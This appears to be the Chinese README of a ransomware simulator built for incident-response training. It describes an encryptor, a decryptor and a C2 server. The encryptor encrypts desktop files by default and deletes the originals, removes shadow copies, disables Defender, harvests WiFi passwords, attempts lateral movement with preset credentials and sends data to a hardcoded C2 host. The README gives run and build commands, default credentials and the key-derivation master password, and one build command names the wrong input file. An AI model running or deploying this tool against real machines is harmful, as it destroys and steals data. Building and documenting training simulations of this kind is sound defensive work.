# 勒索病毒模拟器 v2.0

> ⚠️ 仅供安全培训课堂演示使用，切勿在生产环境运行！

## 目录

- [项目概述](#项目概述)
- [项目结构](#项目结构)
- [快速部署](#快速部署)
- [加密器 (encryptor)](#加密器-encryptor)
- [解密器 (decryptor)](#解密器-decryptor)
- [C2 服务端 (c2_server)](#c2-服务端-c2_server)
- [遥测数据可视化 (telemetry_viewer)](#遥测数据可视化)
- [共享配置 (config)](#共享配置)
- [MITRE ATT&CK 映射](#mitre-attck-映射)
- [加密算法说明](#加密算法说明)
- [打包构建](#打包构建)

---

## 项目概述

本项目模拟勒索病毒的完整攻击链行为，用于安全运营培训课堂的**事件响应演练**。包含三个核心组件：

| 组件 | 文件 | 功能 |
|------|------|------|
| **加密器** | `encryptor.exe` | 模拟勒索病毒攻击链（10 个阶段） |
| **解密器** | `decryptor.exe` | 恢复被加密的文件并清理残留 |
| **C2 服务端** | `c2_server.exe` | 命令与控制面板，接收数据、管理密钥 |

攻击链覆盖 10 个阶段，映射 17 项 MITRE ATT&CK 技术：

```
文件发现 → 文件加密 → 持久化 → 防御规避 → 凭据窃取
→ 网络扫描 → 横向移动 → 数据外泄 → C2通信 → 勒索影响
```

---

## 项目结构

```
ransom_sim/
├── encryptor.py          # 加密器源码
├── decryptor.py          # 解密器源码
├── c2_server.py          # C2 服务端源码
├── config.py             # 共享配置模块
├── requirements.txt      # Python 依赖
├── build.bat             # 打包脚本
├── bg.ico                # 应用图标
├── telemetry_viewer.html # 遥测数据可视化页面
├── 实验操作手册_*.md      # 课堂操作手册
├── create_test_files.ps1 # 测试文件生成脚本
├── dist/                 # 打包产物
│   ├── encryptor.exe
│   ├── decryptor.exe
│   └── c2_server.exe
└── c2_data/              # 服务端持久化数据（自动生成）
    ├── c2_config.json    # 认证配置
    ├── c2_db.json        # 主数据库
    ├── decrypt_keys.json # 密钥备份
    └── c2_report.json    # 事件报告
```

---

## 快速部署

### 环境要求

- Windows 10/11
- Python 3.8+（仅开发环境需要，打包后无需）

### 零参数直接运行

打包后的 exe 可以**双击直接运行**，无需指定任何命令行参数。所有组件均有合理的内置默认值：

| 组件 | 直接运行行为 | 默认值 |
|------|------------|--------|
| `c2_server.exe` | 启动 C2 服务端，监听 `0.0.0.0:8443` | 端口 `8443`，凭据 `admin/admin123` |
| `encryptor.exe` | 加密当前用户桌面，连接内置 C2 地址 | 目标目录 = 桌面，C2 = `10.3.4.61` |
| `decryptor.exe` | 显示帮助信息（需指定 `--target`） | — |

> **说明**：`config.py` 中 `C2_HOST` 默认为 `10.3.4.61`，打包后已内置。如果培训环境的 C2 服务器 IP 不同，需要修改 `config.py` 中的 `C2_HOST` 后重新打包，或运行时通过 `--c2` 参数覆盖。

### 部署步骤

**1. 启动 C2 服务端**

```bash
# 双击运行即可，使用全部默认值
c2_server.exe

# 或自定义参数
c2_server.exe --port 8443 --password MySecurePass
```

启动后访问 `http://<C2_IP>:8443/`，默认登录凭据 `admin / admin123`。

![image-20260606200306524](./assets/image-20260606200306524.png)





**2. 运行加密器（靶机）**

```bash
# 双击运行即可：加密桌面，连接内置 C2
encryptor.exe

# 或自定义参数
encryptor.exe --target C:\TestFiles --c2 <C2_IP>

# 模拟模式（不实际加密）
encryptor.exe --simulate

# 无弹窗模式
encryptor.exe --no-popup
```

![image-20260606200345434](./assets/image-20260606200345434.png)

![image-20260606200902125](./assets/image-20260606200902125.png)

![image-20260606201528579](./assets/image-20260606201528579.png)

**3. 运行解密器（恢复）**

> 解密器是唯一需要指定参数的组件（必须告诉它恢复哪个目录）。

```bash
# 方式一：从 C2 自动获取密钥（推荐）
decryptor.exe --target C:\TestFiles --from-c2 <C2_IP>

# 方式二：手动指定密钥
decryptor.exe --target C:\TestFiles --key <32位密钥>

# 完整清理（解密 + 清除所有残留）
decryptor.exe --target C:\TestFiles --from-c2 <C2_IP> --full-cleanup
```

![image-20260606201015227](./assets/image-20260606201015227.png)

![image-20260606200449391](./assets/image-20260606200449391.png)

---

## 加密器 (encryptor)

### 命令行参数

| 参数 | 短参数 | 说明 | 默认值 |
|------|--------|------|--------|
| `--target` | `-t` | 加密目标目录 | 用户桌面 |
| `--c2` | | C2 服务器地址 | `10.3.4.61`（config.py） |
| `--subnet` | | 扫描网段（如 `192.168.100`） | 自动检测本地 /24 |
| `--simulate` | `-s` | 模拟模式，不实际加密 | 关闭 |
| `--no-popup` | | 不显示勒索弹窗 | 关闭 |

### 攻击链 10 个阶段

| 阶段 | 名称 | MITRE ID | 行为 |
|------|------|----------|------|
| 1 | 文件发现 | T1083 | 扫描目标目录，收集 47 种扩展名文件（<100MB），预扫描敏感关键词 |
| 2 | 文件加密 | T1486 | AES-256-CBC 加密，每文件独立 salt，删除原始文件 |
| 3 | 持久化 | T1547.001, T1053.005 | 写注册表 Run 键 + 创建计划任务（每 5 分钟） |
| 4 | 防御规避 | T1490, T1562.001 | 删除影卷副本、禁用系统恢复、禁用 Defender |
| 5 | 凭据窃取 | T1552.001, T1003.002 | 读取 WiFi 配置文件提取已保存密码 |
| 6 | 网络扫描 | T1046 | 多线程端口扫描（50 线程），扫描 /24 网段 9 个常用端口 |
| 7 | 横向移动 | T1021.002, T1021.001, T1021.003 | SMB/RDP/WMI 尝试，使用 4 组预设凭据 |
| 8 | 数据外泄 | T1048.003, T1071.004 | HTTP POST 上传敏感文件元数据 + DNS 隧道模拟 |
| 9 | C2 通信 | — | 发送心跳（victim_id、decrypt_key、主机信息） |
| 10 | 勒索影响 | T1486, T1491.001, T1489 | 投放勒索信 + 停止 16 项关键服务 |

### 加密文件格式

```
┌──────────────┬──────────────┬──────────────┬──────────────────────┐
│ MARKER (12B) │ VICTIM_ID    │ SALT (16B)   │ AES-CBC 密文         │
│ RANSOMSIM_V2 │ (16B ASCII)  │ 随机盐值     │ Fernet 加密数据       │
└──────────────┴──────────────┴──────────────┴──────────────────────┘
```

### 勒索弹窗

- 全屏置顶 tkinter 窗口
- 显示：受害者 ID、加密文件数、赎金金额（10 BTC）、比特币地址
- 72 小时倒计时（<24 小时变红）
- 安全退出：快速按 **Ctrl+Shift+Q** 三次

### 遥测数据

加密完成后在目标目录生成 `ransom_sim_telemetry.json`，包含：

| 字段 | 内容 |
|------|------|
| `victim_id` | 受害者唯一标识 |
| `statistics` | 发现/加密文件数 |
| `mitre_attack` | 关联的 MITRE 技术映射 |
| `iocs` | IOC 指标（文件/注册表/进程/网络/服务） |
| `event_log` | 完整攻击链时间线 |

---

## 解密器 (decryptor)

### 命令行参数

| 参数 | 短参数 | 说明 | 默认值 |
|------|--------|------|--------|
| `--target` | `-t` | **必填**，加密文件所在目录 | — |
| `--key` | `-k` | 手动指定解密密钥 | — |
| `--victim-id` | | 手动指定受害者 ID（配合 `--from-c2`） | 自动读取 |
| `--from-c2` | | 从 C2 自动获取密钥 | — |
| `--c2-port` | | C2 端口 | `8443` |
| `--full-cleanup` | | 解密后清理所有残留 | 关闭 |

### 自动查找 victim_id

解密器按以下顺序自动查找 victim_id，无需手动指定：

1. `.encrypted` 文件头（MARKER 后 16 字节）
2. `%TEMP%\RANSOMSIM_MARKER\identity.json`
3. `ransom_sim_telemetry.json`
4. 勒索信文本文件

### 完整清理（--full-cleanup）

| 清理项 | 内容 |
|--------|------|
| 注册表 | 删除 `HKCU\...\Run\WindowsUpdateService` |
| 计划任务 | 删除 `Microsoft\Windows\UpdateService` |
| 勒索信 | 删除 `README_FOR_DECRYPT.txt`、`HOW_TO_DECRYPT.txt` |
| 遥测数据 | 删除 `ransom_sim_telemetry.json` |
| 标记目录 | 删除 `%TEMP%\RANSOMSIM_MARKER\` |

---

## C2 服务端 (c2_server)

### 命令行参数

| 参数 | 说明 | 默认值 |
|------|------|--------|
| `--host` | 监听地址 | `0.0.0.0` |
| `--port` | 监听端口 | `8443` |
| `--debug` | Flask 调试模式 | 关闭 |
| `--password` | 覆盖登录密码 | 使用配置文件密码 |

### 控制面板功能

访问 `http://<C2_IP>:8443/`，登录后可见：

| 区域 | 内容 |
|------|------|
| 统计卡片 | 心跳数、感染主机数、外泄批次、外泄文件数、扫描结果数 |
| 感染主机列表 | victim_id、主机名、IP、加密文件数、解密密钥、状态（在线/离线） |
| 数据外泄记录 | 时间、受害者、类型、文件数、摘要、详情查看 |
| 网络扫描结果 | 时间、来源、目标、开放端口 |
| 事件时间线 | 按时间排列的全部事件 |

面板操作：远程解密（生成解密命令）、删除记录、自动刷新（5 秒）、手动刷新、导出报告、退出登录。

![image-20260606200719723](./assets/image-20260606200719723.png)

![image-20260606200740515](./assets/image-20260606200740515.png)



### 认证机制

| 类型 | 路由 | 认证 |
|------|------|------|
| 控制面板 | `GET /` | 🔒 需登录 |
| 面板操作 | `DELETE /api/victim/*`、`DELETE /api/exfil/*`、`POST /api/decrypt_cmd`、`GET /api/report`、`POST /api/clear` | 🔒 需登录 |
| 机器间 API | `POST /api/heartbeat`、`POST /api/exfil`、`POST /api/scan_result`、`POST /api/lateral`、`GET /api/key/*`、`GET /api/keys` | ✅ 白名单 |

凭据存储在 `c2_data/c2_config.json`，首次启动自动生成：

```json
{
  "username": "admin",
  "password": "admin123"
}
```

### API 接口

| 方法 | 路径 | 认证 | 说明 |
|------|------|------|------|
| POST | `/api/heartbeat` | 白名单 | 接收心跳数据 |
| POST | `/api/exfil` | 白名单 | 接收外泄数据 |
| POST | `/api/scan_result` | 白名单 | 接收扫描结果 |
| POST | `/api/lateral` | 白名单 | 接收横向移动日志 |
| GET | `/api/key/<id>` | 白名单 | 查询单个密钥 |
| GET | `/api/keys` | 白名单 | 导出全部密钥 |
| GET | `/api/report` | 需登录 | 生成事件报告 |
| POST | `/api/decrypt_cmd` | 需登录 | 生成解密命令 |
| DELETE | `/api/exfil/<idx>` | 需登录 | 删除外泄记录 |
| DELETE | `/api/victim/<id>` | 需登录 | 删除感染主机 |
| POST | `/api/clear` | 需登录 | 清空全部数据 |

### 数据持久化

| 文件 | 内容 | 特点 |
|------|------|------|
| `c2_data/c2_db.json` | 主数据库（心跳、外泄、扫描、事件） | 原子写入（临时文件+重命名） |
| `c2_data/decrypt_keys.json` | 密钥独立备份 | 独立保存，防止密钥丢失 |
| `c2_data/c2_report.json` | 事件报告 | 按需生成 |
| `c2_data/c2_config.json` | 认证配置 | 首次启动自动生成 |

启动时自动加载历史数据；密钥备份可从心跳丢失中恢复。

---

## 遥测数据可视化

`telemetry_viewer.html` 是独立的可视化页面，浏览器直接打开即可使用，零外部依赖。

### 使用方式

1. 浏览器打开 `telemetry_viewer.html`
2. 拖拽 `ransom_sim_telemetry.json` 到页面，或点击选择文件
3. 自动渲染可视化内容

### 可视化区域

| 区域 | 内容 |
|------|------|
| 攻击概览 | 受害者 ID、耗时、发现/加密文件数、加密率、MITRE 技术数、IOC 数 |
| 基本信息 | 事件类型、版本、时间戳、目标目录、模拟模式 |
| MITRE ATT&CK 矩阵 | 按战术阶段分组，中英文对照，关联官网技术 ID |
| 内网横向拓扑 | SVG 星形拓扑图，受害机→目标机连线，区分成功/失败/仅探测 |
| IOC 威胁指标 | 5 类 IOC 分 Tab 展示（文件/注册表/进程/网络/服务），支持复制 |
| 攻击链时间线 | 垂直时间线，阶段标签带颜色，显示完整事件序列 |

![image-20260606201127259](./assets/image-20260606201127259.png)

![image-20260606201204033](./assets/image-20260606201204033.png)

![image-20260606201251660](./assets/image-20260606201251660.png)

![image-20260606201312003](./assets/image-20260606201312003.png)

---

## 共享配置

`config.py` 是三个组件共用的配置模块。

### 关键配置

| 配置项 | 值 | 说明 |
|--------|-----|------|
| `MASTER_PASSWORD` | `RANSOM_SIM_TRAINING_2025_SECURE` | 密钥派生主密码 |
| `C2_HOST` | `10.3.4.61` | 默认 C2 地址 |
| `C2_PORT` | `8443` | 默认 C2 端口 |
| `TARGET_EXTENSIONS` | 47 种扩展名 | 加密目标文件类型 |
| `EXCLUDE_DIRS` | 14 个目录 | 排除的系统目录 |
| `SERVICES_TO_STOP` | 16 项服务 | 模拟停止的关键服务 |
| `NETWORK_SCAN_CONFIG` | 9 端口 / 0.3s 超时 / 254 主机 | 网络扫描参数 |
| `LATERAL_CREDS` | 4 组凭据 | 横向移动尝试的用户名密码 |
| `EXFIL_CONFIG` | 10 个关键词 / 最多 20 文件 | 数据外泄参数 |

### 工具函数

| 函数 | 说明 |
|------|------|
| `generate_victim_id()` | 生成 16 位受害者 ID（MD5 哈希） |
| `generate_decrypt_key(victim_id)` | 从 victim_id 派生 32 位解密密钥（SHA-256） |
| `derive_fernet_key(salt, victim_id, decrypt_key)` | PBKDF2 派生 Fernet 密钥（10 万次迭代） |
| `generate_file_salt()` | 生成 16 字节随机盐值 |
| `encode_payload(data)` / `decode_payload(raw)` | C2 通信的 base64 编解码 |

---

## MITRE ATT&CK 映射

| 技术 ID | 英文名称 | 中文名称 | 阶段 |
|---------|---------|---------|------|
| T1083 | File and Directory Discovery | 文件和目录发现 | 发现 |
| T1486 | Data Encrypted for Impact | 为影响而加密数据 | 加密/影响 |
| T1547.001 | Boot/Logon Autostart: Registry Run Keys | 注册表运行键 | 持久化 |
| T1053.005 | Scheduled Task | 计划任务 | 持久化 |
| T1490 | Inhibit System Recovery | 阻止系统恢复 | 防御规避 |
| T1562.001 | Disable/Modify Tools | 禁用或修改工具 | 防御规避 |
| T1552.001 | Credentials In Files | 文件中的凭据 | 凭据访问 |
| T1003.002 | Security Account Manager | 安全账户管理器 | 凭据访问 |
| T1046 | Network Service Discovery | 网络服务发现 | 网络发现 |
| T1021.002 | SMB/Windows Admin Shares | SMB 管理共享 | 横向移动 |
| T1021.001 | Remote Desktop Protocol | 远程桌面协议 | 横向移动 |
| T1021.003 | Distributed Component Object Model | 分布式 COM | 横向移动 |
| T1560.001 | Archive Collected Data | 存档收集数据 | 收集 |
| T1048.003 | Exfiltration Over Unencrypted Protocol | 未加密协议渗出 | 渗出 |
| T1071.004 | DNS | DNS 协议 | 渗出 |
| T1491.001 | Internal Defacement | 内部篡改 | 影响 |
| T1489 | Service Stop | 服务停止 | 影响 |

---

## 加密算法说明

### 密钥派生

```
decrypt_key = SHA256("{MASTER_PASSWORD}-{victim_id}")[:32].upper()
fernet_key  = PBKDF2_HMAC_SHA256(
                password = "{decrypt_key}-{victim_id}",
                salt     = 文件级随机 16 字节,
                iterations = 100,000,
                dklen    = 32 字节)
```

### 文件加密

```
Fernet 格式: version(1B) + timestamp(8B) + IV(16B) + AES-CBC密文 + HMAC-SHA256(32B)
加密算法: AES-256-CBC + PKCS7 填充
签名算法: HMAC-SHA256
编码方式: Base64 URL-safe
```

每个文件使用独立的随机 salt，因此同一密钥加密的不同文件密文不同。

---

## 打包构建

### 方式一：运行 build.bat

```bash
build.bat
```

自动完成：检查 Python → 安装依赖 → 构建三个 exe → 验证产物。

### 方式二：手动构建

```bash
pip install pyaes flask pyinstaller

# 加密器
pyinstaller --onefile --icon bg.ico --name encryptor \
    --hidden-import config --hidden-import pyaes --hidden-import tkinter \
    --exclude-module tkinter.tix encryptor.py

# 解密器
pyinstaller --onefile --icon bg.ico --name decryptor \
    --hidden-import config --hidden-import pyaes decryptor.py

# C2 服务端
pyinstaller --onefile --icon bg.ico --name c2_server \
    --hidden-import config --hidden-import pyaes \
    --hidden-import flask --hidden-import jinja2 --hidden-import werkzeug \
    --collect-submodules flask --collect-submodules jinja2 \
    --collect-submodules werkzeug --collect-data flask \
    c2_server.exe
```

### 产物体积

| 文件 | 大小 |
|------|------|
| encryptor.exe | ~10 MB |
| decryptor.exe | ~7 MB |
| c2_server.exe | ~19 MB |
